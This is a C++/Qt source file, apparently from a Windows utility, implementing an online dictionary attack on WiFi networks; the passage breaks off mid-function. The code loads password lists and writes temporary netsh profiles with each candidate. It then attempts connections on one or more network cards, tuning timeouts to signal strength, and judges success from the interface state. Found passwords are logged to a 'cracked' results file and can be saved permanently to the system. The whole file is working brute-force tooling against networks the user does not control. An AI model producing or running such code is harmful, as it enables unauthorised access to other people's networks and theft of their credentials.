#include "OnlineGuessRunner.h"

#include "../dict/DictLineReader.h"
#include "OnlineProfileGuard.h"
#include "OnlineProgressStore.h"
#include "OnlineResultStore.h"

#include <QCryptographicHash>
#include <QDateTime>
#include <QDir>
#include <QElapsedTimer>
#include <QFileInfo>
#include <QStringDecoder>
#include <QStringList>

#include <algorithm>
#include <chrono>
#include <cctype>
#include <QStringList>

#include <climits>
#include <fstream>
#include <system_error>

namespace wifitools {

namespace {

QString ssidQ(const std::string& ssid)
{
    return QString::fromUtf8(ssid.data(), static_cast<qsizetype>(ssid.size()));
}

QString nicQ(const std::string& name)
{
    return QString::fromUtf8(name.data(), static_cast<qsizetype>(name.size()));
}

/// 字典原始字节 → UTF-8 归一化（GBK 保真）：严格 UTF-8 能解则直接用；
/// 否则按本地编码（中文 Windows = GBK）解后转 UTF-8。
std::string normalizeToUtf8(const std::string& raw)
{
    if (raw.empty())
        return raw;
    {
        QStringDecoder utf8(QStringConverter::Utf8);
        const QString text = utf8.decode(QByteArrayView(raw.data(), raw.size()));
        if (!utf8.hasError())
            return raw; // 已经是合法 UTF-8，原样返回
    }
    return QString::fromLocal8Bit(QByteArrayView(raw.data(), raw.size())).toStdString();
}

QString nowIso()
{
    return QDateTime::currentDateTime().toString(Qt::ISODate);
}

QString outcomeText(AttemptOutcome o)
{
    switch (o) {
    case AttemptOutcome::Hit: return QStringLiteral("连接成功");
    case AttemptOutcome::Rejected: return QStringLiteral("密码被拒");
    case AttemptOutcome::Unresolved: return QStringLiteral("结果无法判定");
    case AttemptOutcome::Cancelled: return QStringLiteral("已取消");
    case AttemptOutcome::SetupFailed: return QStringLiteral("临时配置写入失败");
    }
    return QStringLiteral("未知");
}

} // namespace

OnlineGuessRunner::OnlineGuessRunner(QObject* parent)
    : QObject(parent)
{
}

OnlineGuessRunner::~OnlineGuessRunner()
{
    m_cancel.store(true);
    m_paused.store(false);
    if (m_worker.joinable()) {
        m_worker.join();
    }
}

void OnlineGuessRunner::setConfig(const OnlineGuessConfig& cfg)
{
    std::scoped_lock lk(m_mutex);
    m_config = cfg;
}

OnlineGuessConfig OnlineGuessRunner::config() const
{
    std::scoped_lock lk(m_mutex);
    return m_config;
}

void OnlineGuessRunner::setNetshOps(OnlineNetshOps ops)
{
    std::scoped_lock lk(m_mutex);
    m_ops = std::move(ops);
    m_hasOps = true;
}

void OnlineGuessRunner::setConfigMap(const QVariantMap& map)
{
    std::scoped_lock lk(m_mutex);
    auto strList = [](const QVariant& v) {
        QStringList out;
        for (const QVariant& e : v.toList())
            out << e.toString();
        return out;
    };
    if (map.contains(QStringLiteral("interfaces"))) {
        m_config.interfaces.clear();
        for (const QVariant& e : map.value(QStringLiteral("interfaces")).toList()) {
            if (e.typeId() == QMetaType::QVariantMap) {
                const QVariantMap m = e.toMap();
                m_config.interfaces.push_back(
                    OnlineGuessNic{m.value(QStringLiteral("name")).toString().toStdString(),
                                   m.value(QStringLiteral("description")).toString().toStdString()});
            } else {
                m_config.interfaces.push_back(OnlineGuessNic{e.toString().toStdString(), {}});
            }
        }
    }
    if (map.contains(QStringLiteral("targets"))) {
        m_config.targets.clear();
        for (const QVariant& e : map.value(QStringLiteral("targets")).toList()) {
            const QVariantMap m = e.toMap();
            OnlineGuessTarget t;
            t.ssid = m.value(QStringLiteral("ssid")).toString().toStdString();
            t.authentication = m.value(QStringLiteral("authentication")).toString().toStdString();
            t.encryption = m.value(QStringLiteral("encryption")).toString().toStdString();
            t.bssid = m.value(QStringLiteral("bssid")).toString().toStdString();
            if (m.contains(QStringLiteral("nicSignals"))) {
                for (const auto& sv : m.value(QStringLiteral("nicSignals")).toList()) {
                    const auto sm = sv.toMap();
                    t.nicSignals.push_back({
                        sm.value(QStringLiteral("nic")).toString().toStdString(),
                        sm.value(QStringLiteral("signal")).toInt()
                    });
                }
            }
            m_config.targets.push_back(std::move(t));
        }
    }
    if (map.contains(QStringLiteral("dictPaths"))) {
        m_config.dictPaths.clear();
        for (const QString& s : strList(map.value(QStringLiteral("dictPaths"))))
            m_config.dictPaths.push_back(std::filesystem::path(s.toStdWString()));
    }
    const auto setPath = [&](const char* key, std::filesystem::path& dst) {
        if (map.contains(QString::fromLatin1(key))) {
            const QString s = map.value(QString::fromLatin1(key)).toString();
            dst = s.isEmpty() ? std::filesystem::path{} : std::filesystem::path(s.toStdWString());
        }
    };
    setPath("resultFile", m_config.resultFile);
    setPath("progressFile", m_config.progressFile);
    setPath("tempDir", m_config.tempDir);
    setPath("legacyPasswordFile", m_config.legacyPasswordFile);
    setPath("legacyAttemptedFile", m_config.legacyAttemptedFile);
    if (map.contains(QStringLiteral("connectTimeoutSec")))
        m_config.connectTimeoutSec = map.value(QStringLiteral("connectTimeoutSec")).toInt();
    if (map.contains(QStringLiteral("disconnectTimeoutSec")))
        m_config.disconnectTimeoutSec = map.value(QStringLiteral("disconnectTimeoutSec")).toInt();
    if (map.contains(QStringLiteral("connectPollMs")))
        m_config.connectPollMs = map.value(QStringLiteral("connectPollMs")).toInt();
    if (map.contains(QStringLiteral("disconnectPollMs")))
        m_config.disconnectPollMs = map.value(QStringLiteral("disconnectPollMs")).toInt();
    if (map.contains(QStringLiteral("intervalMs")))
        m_config.intervalMs = map.value(QStringLiteral("intervalMs")).toInt();
    if (map.contains(QStringLiteral("retryCount")))
        m_config.retryCount = map.value(QStringLiteral("retryCount")).toInt();
    if (map.contains(QStringLiteral("retryIntervalMs")))
        m_config.retryIntervalMs = map.value(QStringLiteral("retryIntervalMs")).toInt();
    if (map.contains(QStringLiteral("loopOrder")))
        m_config.loopOrder = map.value(QStringLiteral("loopOrder")).toString();
    if (map.contains(QStringLiteral("stopOnFirstSuccess")))
        m_config.stopOnFirstSuccess = map.value(QStringLiteral("stopOnFirstSuccess")).toBool();
    if (map.contains(QStringLiteral("rememberAndConnect")))
        m_config.rememberAndConnect = map.value(QStringLiteral("rememberAndConnect")).toBool();
    if (map.contains(QStringLiteral("adaptiveTiming")))
        m_config.adaptiveTiming = map.value(QStringLiteral("adaptiveTiming")).toBool();
    // resumeEnabled 是一次性消费：不带该键时默认关，避免上次续跑残留到下次从头开始
    if (map.contains(QStringLiteral("resumeEnabled")))
        m_config.resumeEnabled = map.value(QStringLiteral("resumeEnabled")).toBool();
    else
        m_config.resumeEnabled = false;
}

void OnlineGuessRunner::start()
{
    std::scoped_lock lk(m_lifeMutex);
    if (m_running.load())
        return;
    m_cancel.store(false);
    m_paused.store(false);
    m_stopAll.store(false);
    if (m_worker.joinable())
        m_worker.join();
    m_running.store(true);
    try {
        m_worker = std::thread([this] {
            // 候选表/并集在大字典下可能抛 bad_alloc：不能让异常穿过线程边界直接 terminate
            //（那样断点不落、临时配置残留），统一转成「失败退出 + 明确日志」。
            try {
                run();
            } catch (const std::exception& e) {
                emit logMessage(QStringLiteral("[错误] 任务异常终止：%1")
                                    .arg(QString::fromUtf8(e.what())));
                finishLocked(1, QStringLiteral("出错"));
            } catch (...) {
                emit logMessage(QStringLiteral("[错误] 任务异常终止（未知错误）"));
                finishLocked(1, QStringLiteral("出错"));
            }
        });
    } catch (const std::exception& e) {
        m_running.store(false);
        emit logMessage(QStringLiteral("[错误] 启动工作线程失败：%1")
                            .arg(QString::fromUtf8(e.what())));
        emit finished(1);
    } catch (...) {
        m_running.store(false);
        emit logMessage(QStringLiteral("[错误] 启动工作线程失败（未知错误）"));
        emit finished(1);
    }
}

void OnlineGuessRunner::cancel()
{
    m_cancel.store(true);
}

void OnlineGuessRunner::setPaused(bool paused)
{
    if (m_paused.exchange(paused) == paused)
        return;
    emit logMessage(paused ? QStringLiteral("已暂停：当前尝试结束后停住")
                           : QStringLiteral("已恢复"));
    emit pausedChanged(paused);
}

bool OnlineGuessRunner::isPaused() const
{
    return m_paused.load();
}

void OnlineGuessRunner::setResumeEnabled(bool resume)
{
    std::scoped_lock lk(m_mutex);
    m_config.resumeEnabled = resume;
}

void OnlineGuessRunner::discardProgress()
{
    OnlineGuessConfig cfg;
    {
        std::scoped_lock lk(m_mutex);
        cfg = m_config;
        m_config.resumeEnabled = false;
    }
    OnlineProgressStore store(cfg.progressFile);
    store.clear();
}

QString OnlineGuessRunner::formatEta(qint64 totalSeconds)
{
    if (totalSeconds < 0)
        return QStringLiteral("—");
    if (totalSeconds < 60)
        return QStringLiteral("约 %1 秒").arg(totalSeconds);
    if (totalSeconds < 3600)
        return QStringLiteral("约 %1 分 %2 秒").arg(totalSeconds / 60).arg(totalSeconds % 60);
    if (totalSeconds < 86400) {
        return QStringLiteral("约 %1 小时 %2 分")
            .arg(totalSeconds / 3600)
            .arg((totalSeconds % 3600) / 60);
    }
    return QStringLiteral("约 %1 天 %2 小时")
        .arg(totalSeconds / 86400)
        .arg((totalSeconds % 86400) / 3600);
}

bool OnlineGuessRunner::isConnectedState(const std::string& state)
{
    std::string s = state;
    s.erase(0, s.find_first_not_of(" \t\r\n"));
    const auto last = s.find_last_not_of(" \t\r\n");
    if (last != std::string::npos)
        s.erase(last + 1);
    std::string lowered = s;
    std::transform(lowered.begin(), lowered.end(), lowered.begin(), [](unsigned char c) {
        return static_cast<char>(std::tolower(c));
    });
    if (lowered == "connected")
        return true;
    // 中文无大小写，原串比：已连接 / 已連線
    return s == "\xe5\xb7\xb2\xe8\xbf\x9e\xe6\x8e\xa5"
        || s == "\xe5\xb7\xb2\xe9\x80\xa3\xe7\xb7\x9a";
}

QString OnlineGuessRunner::progressFingerprint(const OnlineGuessConfig& cfg)
{
    QStringList parts;
    parts << QStringLiteral("online-progress-v2");
    for (const auto& t : cfg.targets) {
        parts << QString::fromStdString(t.identity()) + QLatin1Char('|')
                + QString::fromStdString(t.ssid) + QLatin1Char('|')
                + QString::fromStdString(t.authentication) + QLatin1Char('|')
                + QString::fromStdString(t.encryption);
    }
    for (const auto& p : cfg.dictPaths) {
        // 用 路径+大小+修改时间 做指纹，不再全量哈希内容（P2-4）：启动时零读取开销。
        const QFileInfo info(QString::fromStdWString(p.wstring()));
        parts << QDir::fromNativeSeparators(info.absoluteFilePath()) + QLatin1Char('|')
                + QString::number(info.size()) + QLatin1Char('|')
                + QString::number(info.lastModified().toMSecsSinceEpoch());
    }
    parts << cfg.loopOrder;
    return QString::fromLatin1(
        QCryptographicHash::hash(parts.join(QLatin1Char('\x1F')).toUtf8(),
                                 QCryptographicHash::Sha1)
            .toHex());
}

QString OnlineGuessRunner::dictLabel(const std::vector<std::filesystem::path>& paths)
{
    QStringList names;
    for (const auto& p : paths)
        names << QString::fromStdWString(p.filename().wstring());
    return names.join(QStringLiteral(", "));
}

bool OnlineGuessRunner::takeGapCancel()
{
    if (!m_cancel.load())
        return false;
    emit logMessage(QStringLiteral("任务已取消"));
    return true;
}

void OnlineGuessRunner::sleepSlice(int totalMs)
{
    const int slice = 50;
    int remaining = totalMs;
    while (remaining > 0 && !m_cancel.load() && !m_stopAll.load()) {
        const int chunk = std::min(slice, remaining);
        std::this_thread::sleep_for(std::chrono::milliseconds(chunk));
        remaining -= chunk;
    }
}

bool OnlineGuessRunner::waitIfPaused()
{
    while (m_paused.load()) {
        if (m_cancel.load()) {
            emit logMessage(QStringLiteral("任务已取消"));
            return true;
        }
        if (m_stopAll.load() || m_fatal.load()) {
            return true;
        }
        std::this_thread::sleep_for(std::chrono::milliseconds(100));
    }
    return m_cancel.load() || m_stopAll.load() || m_fatal.load();
}

void OnlineGuessRunner::finishLocked(int exitCode, const QString& statusText)
{
    m_running.store(false);
    m_statusCachePct = -1;
    if (!statusText.isEmpty())
        emit progressChanged(statusText);
    emit finished(exitCode);
}

void OnlineGuessRunner::setTargetStatus(TargetRuntime& t, const QString& status, const QString& note)
{
    std::lock_guard<std::recursive_mutex> lk(m_stateMutex);
    t.progress->status = status;
    if (!note.isEmpty())
        t.note = note;
    emit targetStatusChanged(QString::fromStdString(t.identity), ssidQ(t.target.ssid), status,
                             t.progress->tried, t.progress->total, note);
}

void OnlineGuessRunner::updateTraversed()
{
    std::lock_guard<std::recursive_mutex> lk(m_stateMutex);
    updateTraversedLocked();
}

void OnlineGuessRunner::updateTraversedLocked()
{
    qint64 sum = 0;
    for (const auto& t : m_targets) {
        if (!t.progress)
            continue;
        sum += std::min<qint64>(std::max<qint64>(t.progress->cursor, 0),
                                std::max<qint64>(t.progress->total, 0));
    }
    m_traversed = std::min(sum, m_total);
}

QVariantMap OnlineGuessRunner::statusSnapshot(const OnlineGuessConfig& cfg, const QString& dictName,
                                              const QString& progressText,
                                              const QString& statusText) const
{
    std::lock_guard<std::recursive_mutex> lk(m_stateMutex);
    QVariantMap info;
    const int pct =
        m_total > 0 ? static_cast<int>(m_traversed * 100 / m_total) : 0;
    qint64 avgMs = 0;
    if (!m_samples.empty()) {
        qint64 sum = 0;
        for (const qint64 v : m_samples)
            sum += v;
        avgMs = sum / static_cast<qint64>(m_samples.size());
    }
    const qint64 remaining = std::max<qint64>(m_total - m_traversed, 0);
    const qint64 etaSec = avgMs > 0 ? remaining * avgMs / 1000 : -1;
    info[QStringLiteral("dict")] = dictName;
    info[QStringLiteral("speed")] =
        avgMs > 0 ? QStringLiteral("约 %1 秒/个").arg(QString::number(avgMs / 1000.0, 'f', 1))
                  : QStringLiteral("—");
    info[QStringLiteral("progress")] = pct;
    info[QStringLiteral("progressText")] = progressText;
    info[QStringLiteral("cracked")] = m_crackedCount;
    info[QStringLiteral("total")] = cfg.targets.size();
    info[QStringLiteral("status")] = statusText;
    info[QStringLiteral("eta")] = etaSec >= 0 ? formatEta(etaSec) : QStringLiteral("—");
    return info;
}

void OnlineGuessRunner::emitStatus(const OnlineGuessConfig& cfg, const QString& dictName,
                                   const QString& progressText, const QString& statusText)
{
    updateTraversed();
    emit guessStatusChanged(statusSnapshot(cfg, dictName, progressText, statusText));
}

bool OnlineGuessRunner::saveProgress(const OnlineGuessConfig& cfg)
{
    std::lock_guard<std::recursive_mutex> lk(m_stateMutex);
    if (!m_progress || cfg.progressFile.empty())
        return true;
    if (!m_progress->save()) {
        if (!m_progressWriteFailed) {
            m_progressWriteFailed = true;
            emit logMessage(QStringLiteral("[错误] 进度写入失败：%1")
                                .arg(QString::fromStdWString(cfg.progressFile.wstring())));
        }
        return false;
    }
    return true;
}

bool OnlineGuessRunner::recordCracked(const OnlineGuessConfig& cfg, const TargetRuntime& t,
                                      const std::optional<std::string>& password)
{
    std::lock_guard<std::recursive_mutex> lk(m_stateMutex);
    const QString sid = ssidQ(t.target.ssid);
    if (m_results && !cfg.resultFile.empty()) {
        OnlineCrackedRecord rec;
        rec.ssid = t.target.ssid;
        rec.bssid = t.target.bssid;
        rec.encryption = t.isOpen ? "open" : t.target.encryption;
        rec.password = password.value_or("");
        rec.crackedAt = nowIso();
        // add() 的 false 既可能是「去重命中」也可能是「写盘失败」；两者混为一谈会把
        // 「同一个 AP 再次猜中同一密码」（重跑/重复勾选）误判成写盘失败并中止任务。
        // 先用 passwordForExact 判重：已有同一密码 = 幂等成功，不再 add。
        const auto existing = m_results->passwordForExact(t.identity);
        const bool duplicate = existing.has_value() && *existing == rec.password;
        if (!duplicate && !m_results->add(rec)) {
            emit logMessage(QStringLiteral("[错误] 无法写入已猜中文件：%1")
                                .arg(QString::fromStdWString(cfg.resultFile.wstring())));
            m_fatal = true;
            return false;
        }
    }
    ++m_crackedCount;
    emit networkCracked(QString::fromStdString(t.target.bssid), sid,
                        password.has_value() ? QString::fromStdString(*password) : QString());
    emit logMessage(QStringLiteral("[信息] 连接成功：%1%2")
                        .arg(sid, password.has_value()
                                     ? QStringLiteral("（密码已保存）")
                                     : QStringLiteral("（开放网络，无需密码）")));
    return true;
}

bool OnlineGuessRunner::waitDisconnected(const OnlineNetshOps& ops, const OnlineGuessConfig& cfg,
                                         const QString& iface, const std::string& ifaceName)
{
    if (!ops.showInterfaces)
        return false;
    QElapsedTimer timer;
    timer.start();
    const qint64 timeout = std::max(0, cfg.disconnectTimeoutSec) * 1000LL;
    while (timer.elapsed() < timeout) {
        if (m_cancel.load())
            return false;
        const NetshResult r = ops.showInterfaces(iface);
        if (r.ok) {
            const auto list = NetshOutput::parseInterfaces(r.stdoutText.toStdString());
            for (const auto& e : list) {
                if (nicQ(e.name) != iface)
                    continue;
                if (NetshOutput::isDisconnectedState(e.state) || e.state.empty())
                    return true;
                if (isConnectedState(e.state) && e.ssid == ifaceName)
                    return true; // 同一目标：视为已就绪，交给 connect 覆盖
            }
        }
        sleepSlice(std::max(50, cfg.disconnectPollMs));
    }
    return false;
}

int OnlineGuessRunner::calculateTimeoutSec(int baseTimeoutSec, int signal, bool adaptiveTiming)
{
    if (!adaptiveTiming)
        return std::max(1, baseTimeoutSec);
    double factor = 1.0;
    if (signal >= 75)
        factor = 0.65;
    else if (signal >= 50)
        factor = 1.0;
    else if (signal >= 25)
        factor = 1.5;
    else
        factor = 1.8;
    return std::clamp(static_cast<int>(std::round(std::max(1, baseTimeoutSec) * factor)), 4, 25);
}

int OnlineGuessRunner::calculateIntervalMs(int baseIntervalMs, int signal, bool adaptiveTiming)
{
    if (baseIntervalMs <= 0)
        return 0;
    if (!adaptiveTiming)
        return baseIntervalMs;
    double factor = 1.0;
    if (signal >= 75)
        factor = 0.65;
    else if (signal >= 50)
        factor = 1.0;
    else if (signal >= 25)
        factor = 1.5;
    else
        factor = 1.8;
    return std::clamp(static_cast<int>(std::round(baseIntervalMs * factor)), 1000, 10000);
}

QString OnlineGuessRunner::nicCode(const QString& ifaceName) const
{
    std::scoped_lock lk(m_mutex);
    for (size_t i = 0; i < m_config.interfaces.size(); ++i) {
        if (QString::fromStdString(m_config.interfaces[i].name) == ifaceName) {
            if (i < 26)
                return QStringLiteral("[%1]").arg(QChar(static_cast<ushort>('A' + i)));
            return QStringLiteral("[%1]").arg(i + 1);
        }
    }
    return QStringLiteral("[-]");
}

QString OnlineGuessRunner::nicDisplayName(const QString& ifaceName) const
{
    std::scoped_lock lk(m_mutex);
    for (size_t i = 0; i < m_config.interfaces.size(); ++i) {
        if (QString::fromStdString(m_config.interfaces[i].name) == ifaceName) {
            if (i < 26)
                return QStringLiteral("网卡%1").arg(QChar(static_cast<ushort>('A' + i)));
            return QStringLiteral("网卡%1").arg(i + 1);
        }
    }
    if (!m_config.interfaces.empty())
        return QStringLiteral("网卡A");
    return QStringLiteral("网卡");
}

OnlineGuessRunner::AttemptInfo OnlineGuessRunner::waitConnected(
    const OnlineNetshOps& ops, const OnlineGuessConfig& cfg, const QString& iface,
    const std::string& ssid, const QString& profileName, int timeoutSec)
{
    if (!ops.showInterfaces)
        return {AttemptOutcome::Unresolved, QStringLiteral("未提供状态查询")};
    QElapsedTimer timer;
    timer.start();
    const qint64 timeout = std::max(1, timeoutSec) * 1000LL;
    int polls = 0;
    int readFails = 0;
    bool sawTransition = false;
    bool sawForeign = false;
    while (timer.elapsed() < timeout) {
        if (m_cancel.load())
            return {AttemptOutcome::Cancelled, QStringLiteral("取消")};
        const NetshResult r = ops.showInterfaces(iface);
        ++polls;
        if (!r.ok) {
            ++readFails;
        } else {
            const auto list = NetshOutput::parseInterfaces(r.stdoutText.toStdString());
            const OnlineInterface* me = nullptr;
            for (const auto& e : list) {
                if (nicQ(e.name) == iface) {
                    me = &e;
                    break;
                }
            }
            if (!me) {
                ++readFails;
            } else {
                const std::string prof = me->profile;
                if (isConnectedState(me->state) && me->ssid == ssid) {
                    if (!prof.empty() && prof != profileName.toStdString() && prof != ssid) {
                        return {AttemptOutcome::Unresolved,
                                QStringLiteral("本机已有同名 WiFi 的其它配置正在连接，不能判定")};
                    }
                    return {AttemptOutcome::Hit, QString()};
                }
                if (!me->ssid.empty() && me->ssid != ssid)
                    sawForeign = true;
                if (NetshOutput::isTransitionState(me->state))
                    sawTransition = true;
            }
        }
        sleepSlice(std::max(50, cfg.connectPollMs));
    }
    if (m_cancel.load())
        return {AttemptOutcome::Cancelled, QStringLiteral("取消")};
    if (polls == 0 || readFails * 2 > polls)
        return {AttemptOutcome::Unresolved, QStringLiteral("无法读取网卡状态")};
    if (sawForeign)
        return {AttemptOutcome::Unresolved, QStringLiteral("网卡已连接到其它网络")};
    if (sawTransition)
        return {AttemptOutcome::Rejected, QStringLiteral("认证未通过")};
    return {AttemptOutcome::Unresolved, QStringLiteral("未建立连接（无握手响应）")};
}

OnlineGuessRunner::AttemptInfo OnlineGuessRunner::tryOnIface(
    const OnlineNetshOps& ops, const OnlineGuessConfig& cfg, const TargetRuntime& t,
    const std::optional<std::string>& password, const QString& iface)
{
    const std::string ssid = t.target.ssid;
    const QString profileName = QString::fromStdString(makeProfileName());
    const std::string profile = profileName.toStdString();
    const std::filesystem::path xmlPath = cfg.tempDir / (profile + ".xml");

    // 断开当前连接（不动用户 profile；我们自己的临时配置在守卫里清理）。
    if (ops.disconnect) {
        ops.disconnect(iface);
        if (m_cancel.load())
            return {AttemptOutcome::Cancelled, QStringLiteral("取消")};
        waitDisconnected(ops, cfg, iface, ssid);
        if (m_cancel.load())
            return {AttemptOutcome::Cancelled, QStringLiteral("取消")};
    }

    OnlineProfileGuard guard(cfg.tempDir, profile, ssid, iface.toStdString(),
                             [&ops](const QString& name, const QString& nic) {
                                 if (ops.deleteProfile)
                                     ops.deleteProfile(name, nic);
                             });

    OnlineProfileWriteRequest req{cfg.tempDir,
                                  profile + ".xml",
                                  profile,
                                  ssid,
                                  password,
                                  t.target.authentication,
                                  t.target.encryption};
    if (!ops.writeProfile || !ops.writeProfile(req)) {
        guard.release();
        return {AttemptOutcome::SetupFailed,
                QStringLiteral("临时目录不可写：%1")
                    .arg(QString::fromStdWString(cfg.tempDir.wstring()))};
    }

    if (!ops.addProfile) {
        guard.release();
        return {AttemptOutcome::Unresolved, QStringLiteral("未提供导入配置能力")};
    }
    const NetshResult add = ops.addProfile(QString::fromStdWString(xmlPath.wstring()), iface);
    if (!add.ok) {
        guard.release();
        if (m_cancel.load())
            return {AttemptOutcome::Cancelled, QStringLiteral("取消")};
        return {AttemptOutcome::Unresolved, QStringLiteral("导入临时配置失败")};
    }
    guard.markAdded();

    if (m_cancel.load()) {
        guard.release();
        return {AttemptOutcome::Cancelled, QStringLiteral("取消")};
    }
    if (!ops.connect) {
        guard.release();
        return {AttemptOutcome::Unresolved, QStringLiteral("未提供连接能力")};
    }
    const NetshResult con = ops.connect(profileName, ssidQ(ssid), iface);
    if (!con.ok) {
        guard.release();
        if (m_cancel.load())
            return {AttemptOutcome::Cancelled, QStringLiteral("取消")};
        return {AttemptOutcome::Unresolved, QStringLiteral("发起连接失败")};
    }

    const int signal = t.target.signalOn(iface.toStdString());
    const int timeoutSec = calculateTimeoutSec(cfg.connectTimeoutSec, signal, cfg.adaptiveTiming);
    const AttemptInfo result = waitConnected(ops, cfg, iface, ssid, profileName, timeoutSec);
    if (result.outcome == AttemptOutcome::Hit && cfg.rememberAndConnect) {
        // 猜中正确密码：生成正式无线配置（以真实 SSID 为 Profile 名）写入系统，保持连接并永久记住密码
        const std::string officialXmlName = "official-" + profile + ".xml";
        OnlineProfileWriteRequest officialReq{
            cfg.tempDir,
            officialXmlName,
            ssid,
            ssid,
            password,
            t.target.authentication,
            t.target.encryption
        };
        if (ops.writeProfile && ops.writeProfile(officialReq) && ops.addProfile) {
            const std::filesystem::path officialPath = cfg.tempDir / officialXmlName;
            ops.addProfile(QString::fromStdWString(officialPath.wstring()), iface);
            // 释放临时 profile，不留垃圾临时配置
            guard.release();
            // 命令网卡平滑连接到刚写入系统的正式 Profile 上
            if (ops.connect) {
                ops.connect(ssidQ(ssid), ssidQ(ssid), iface);
            }
            std::error_code ignored;
            std::filesystem::remove(officialPath, ignored);
            emit logMessage(QStringLiteral("[成功] 已将「%1」配置保存至 Windows 系统并保持连接").arg(ssidQ(ssid)));
            return result;
        }
    }
    // 无论成功/失败/取消：删掉我们自己的临时 profile（deleteProfile 走忽略 cancel 的实现）。
    guard.release();
    return result;
}

OnlineGuessRunner::AttemptInfo OnlineGuessRunner::tryCombo(
    const OnlineNetshOps& ops, const OnlineGuessConfig& cfg, const TargetRuntime& t,
    const std::optional<std::string>& password, const QString& /*dictName*/, qint64 /*position*/,
    const std::vector<QString>& ifaces)
{
    AttemptInfo last{AttemptOutcome::Unresolved, QStringLiteral("没有可用网卡")};
    const int retries = std::max(0, cfg.retryCount);
    for (int attempt = 0; attempt <= retries; ++attempt) {
        if (attempt > 0) {
            // 原地重试：目标不可用/无法判定时同一密码再来一次，游标不推进。
            sleepSlice(std::max(0, cfg.retryIntervalMs));
            if (m_cancel.load() || m_stopAll.load())
                return {AttemptOutcome::Cancelled, QStringLiteral("取消")};
        }
        // 并行模式下 ifaces 只有一张（本线程的卡）；串行模式是全部网卡。
        for (const auto& iface : ifaces) {
            if (m_cancel.load() || m_stopAll.load())
                return {AttemptOutcome::Cancelled, QStringLiteral("取消")};
            if (!t.target.isVisibleOn(iface.toStdString()))
                continue;
            AttemptInfo r = tryOnIface(ops, cfg, t, password, iface);
            last = r;
            switch (r.outcome) {
            case AttemptOutcome::Hit:
            case AttemptOutcome::Cancelled:
            case AttemptOutcome::SetupFailed:
                return r;
            case AttemptOutcome::Rejected:
                // 同一密码换卡大概率同样结果：不在其余网卡上重复烧一个超时。
                return r;
            case AttemptOutcome::Unresolved:
                // 换下一张卡（可能是这张卡信号/驱动问题）；都失败则进入重试。
                continue;
            }
        }
        if (last.outcome == AttemptOutcome::Hit || last.outcome == AttemptOutcome::Cancelled
            || last.outcome == AttemptOutcome::SetupFailed)
            return last;
    }
    return last;
}

bool OnlineGuessRunner::processPosition(const OnlineNetshOps& ops, const OnlineGuessConfig& cfg,
                                        const QString& dictName,
                                        const std::vector<QString>& ifaces, TargetRuntime& t,
                                        qint64 pos, bool retryPass,
                                        std::chrono::steady_clock::time_point& lastAttemptEnd)
{
    if (m_cancel.load() || m_stopAll.load())
        return false;
    if (waitIfPaused())
        return false;
    const int signal = t.target.signalOn(ifaces.empty() ? "" : ifaces.front().toStdString());
    const int actualIntervalMs = calculateIntervalMs(cfg.intervalMs, signal, cfg.adaptiveTiming);
    if (actualIntervalMs > 0) {
        const auto target = lastAttemptEnd + std::chrono::milliseconds(actualIntervalMs);
        const auto now = std::chrono::steady_clock::now();
        if (target > now) {
            const auto remain =
                std::chrono::duration_cast<std::chrono::milliseconds>(target - now).count();
            sleepSlice(static_cast<int>(remain));
        }
    }
    if (m_cancel.load() || m_stopAll.load())
        return false;

    auto& prog = *t.progress;
    const auto& pw = t.candidates[static_cast<size_t>(pos)];
    const QString sid = ssidQ(t.target.ssid);
    const QString progressText =
        QStringLiteral("%1：%2/%3").arg(sid).arg(pos + 1).arg(prog.total);
    const QString code = ifaces.empty() ? QString() : nicCode(ifaces.front());
    const QString prefix = code.isEmpty() ? QString() : QStringLiteral("%1 ").arg(code);
    emit progressChanged(QStringLiteral("%1正在尝试 %2（%3/%4）").arg(prefix, sid).arg(pos + 1).arg(prog.total));

    const QString nicLabel = nicDisplayName(ifaces.empty() ? QString() : ifaces.front());
    const QString testingStatus = QStringLiteral("%1测试中...").arg(nicLabel);
    setTargetStatus(t, testingStatus);

    const auto start = std::chrono::steady_clock::now();
    const AttemptInfo info = tryCombo(ops, cfg, t, pw, dictName, pos, ifaces);
    lastAttemptEnd = std::chrono::steady_clock::now();
    const qint64 elapsedMs =
        std::chrono::duration_cast<std::chrono::milliseconds>(lastAttemptEnd - start).count();

    // tried 只统计「有明确结论」的尝试（Hit/Rejected）；Unresolved 说明这次连接
    // 根本没被判读，算进去会让「已试 N 条」虚高、也会让续跑跳过本该重试的密码。
    const bool countable =
        info.outcome == AttemptOutcome::Hit || info.outcome == AttemptOutcome::Rejected;
    {
        std::lock_guard<std::recursive_mutex> lk(m_stateMutex);
        if (info.outcome != AttemptOutcome::Cancelled
            && info.outcome != AttemptOutcome::SetupFailed) {
            m_samples.push_back(elapsedMs);
            if (m_samples.size() > kSpeedWindow)
                m_samples.pop_front();
            ++m_triedTotal;
            if (countable)
                ++prog.tried;
        }
    }

    if (info.outcome == AttemptOutcome::Cancelled) {
        emit logMessage(QStringLiteral("任务已取消"));
        return false;
    }
    if (info.outcome == AttemptOutcome::SetupFailed) {
        {
            std::lock_guard<std::recursive_mutex> lk(m_stateMutex);
            ++m_setupFailures;
        }
        emit logMessage(QStringLiteral("[错误] %1").arg(info.detail));
        m_fatal.store(true);
        return false;
    }

    if (info.outcome == AttemptOutcome::Hit) {
        t.consecutiveUnresolved = 0;
        // 先写结果文件：若写盘失败，不推进游标、不标 cracked，安全回滚
        if (!recordCracked(cfg, t, pw)) {
            setTargetStatus(t, QStringLiteral("待重试"), QStringLiteral("写入已猜中文件失败"));
            return false;
        }
        t.cracked = true;
        t.completed = true;
        {
            std::lock_guard<std::recursive_mutex> lk(m_stateMutex);
            prog.cracked = true;
            prog.cursor = prog.total; // 该目标已解决：剩余候选不再尝试，进度直接到头
            updateTraversedLocked();
        }
        setTargetStatus(t, QStringLiteral("已猜中"));
        if (cfg.stopOnFirstSuccess) {
            // 与 cancel 区分：这是「已成功、其余不用再试」，不算用户取消。
            m_stopAll.store(true);
        }
    } else if (info.outcome == AttemptOutcome::Rejected) {
        t.consecutiveUnresolved = 0;
        {
            std::lock_guard<std::recursive_mutex> lk(m_stateMutex);
            prog.cursor = pos + 1;
            updateTraversedLocked();
        }
        setTargetStatus(t, testingStatus);
    } else { // Unresolved
        Q_UNUSED(retryPass);
        {
            std::lock_guard<std::recursive_mutex> lk(m_stateMutex);
            prog.cursor = pos + 1;
            // 开放网络无需密码候选，不应加入 pending 待重试区间（避免死循环弹续跑）
            if (!t.isOpen) {
                prog.addPending(pos, pos + 1);
            }
            updateTraversedLocked();
        }
        ++t.consecutiveUnresolved;
